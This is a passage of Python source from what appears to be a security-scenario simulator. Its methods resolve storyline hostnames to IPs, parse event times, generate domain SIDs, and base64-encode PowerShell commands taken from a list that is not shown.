            hostname = parsed_url.hostname
            port = parsed_url.port
        except ValueError:
            logger.debug("Ignoring malformed HTTP URL from storyline command: %s", http_url)
            return None

        if not hostname:
            return None

        return hostname, port or (443 if parsed_url.scheme.lower() == "https" else 80)

    def _resolve_storyline_network_target(self, target: str) -> str | None:
        """Resolve a storyline command target host/IP to an environment IP when possible."""
        lowered = target.rstrip(".").lower()
        if process_helpers._IPV4_LITERAL_RE.fullmatch(lowered):
            return target
        ad_domain = getattr(self, "_ad_domain", "")
        for system in self.scenario.environment.systems:
            candidates = {
                system.hostname.lower(),
                system.ip,
            }
            if ad_domain:
                candidates.add(f"{system.hostname}.{ad_domain}".lower())
            if lowered in candidates:
                return system.ip
        return None

    def _storyline_authored_ip_for_hostname(self, hostname: str) -> str | None:
        """Return an explicit storyline IP for an external hostname when one exists."""
        lowered = hostname.rstrip(".").lower()
        return self._storyline_authored_ip_index().get(lowered)

    def _storyline_authored_ip_index(self) -> dict[str, str]:
        """Build a cached hostname-to-authored-IP index from storyline specs."""
        cached = getattr(self, "_storyline_authored_ip_by_hostname", None)
        if cached is not None:
            return cached

        authored_ips: dict[str, str] = {}
        for story_event in getattr(self.scenario, "storyline", []):
            for spec in getattr(story_event, "events", []):
                event_hostname = self._storyline_spec_value(spec, "hostname")
                dst_ip = self._storyline_spec_value(spec, "dst_ip")
                self._record_storyline_authored_ip(
                    authored_ips,
                    hostname=event_hostname,
                    ip=dst_ip,
                )

                query = self._storyline_spec_value(spec, "query")
                answer = self._storyline_spec_value(spec, "answer")
                self._record_storyline_authored_ip(
                    authored_ips,
                    hostname=query,
                    ip=answer,
                )

        self._storyline_authored_ip_by_hostname = authored_ips
        return authored_ips

    @staticmethod
    def _record_storyline_authored_ip(
        authored_ips: dict[str, str],
        *,
        hostname: Any,
        ip: Any,
    ) -> None:
        """Record the first valid authored IP for a normalized storyline hostname."""
        if (
            not hostname
            or not isinstance(ip, str)
            or not process_helpers._IPV4_LITERAL_RE.fullmatch(ip)
        ):
            return
        lowered = str(hostname).rstrip(".").lower()
        authored_ips.setdefault(lowered, ip)

    @staticmethod
    def _storyline_spec_value(spec: Any, field_name: str) -> Any:
        """Read a typed or raw storyline event field."""
        if isinstance(spec, dict):
            return spec.get(field_name)
        return getattr(spec, field_name, None)

    def _parse_storyline_time(self, time_str: str) -> datetime:
        """Parse storyline event time to absolute datetime.

        Supports:
        - ISO 8601 absolute time: "2024-01-15T10:30:00Z"
        - Relative offset (duration): "+2h30m"
        - Relative offset (seconds): "+7200"

        Args:
            time_str: Time string to parse

        Returns:
            Absolute datetime (UTC)

        Raises:
            ValueError: If time format is invalid
        """
        if time_str[0].isdigit() and len(time_str) > 10:
            return parse_iso8601(time_str)

        if time_str.startswith("+"):
            offset_str = time_str[1:]
            if offset_str.isdigit():
                offset = timedelta(seconds=int(offset_str))
            else:
                offset = parse_duration(offset_str)
            return self.start_time + offset

        raise ValueError(f"Invalid storyline time format: {time_str}")

    def _make_domain_sid(self, rid: int | None = None) -> str:
        """Generate a SID using the scenario's domain SID prefix."""
        rng = _get_rng()
        for sid in self.activity_generator.sid_registry.values():
            if sid.startswith("S-1-5-21-") and sid.count("-") == 7:
                prefix = "-".join(sid.split("-")[:7])
                return f"{prefix}-{rid or rng.randint(1100, 9999)}"
        return f"S-1-5-21-{rng.randint(100000000, 999999999)}-{rng.randint(100000000, 999999999)}-{rng.randint(100000000, 999999999)}-{rid or rng.randint(1100, 9999)}"

    def _generate_encoded_powershell(self, seed: int) -> str:
        """Generate a realistic base64-encoded PowerShell command.

        PowerShell -enc expects UTF-16LE encoded base64.
        """
        rng = _get_rng()
        cmd = rng.choice(POWERSHELL_COMMANDS)
        return base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")
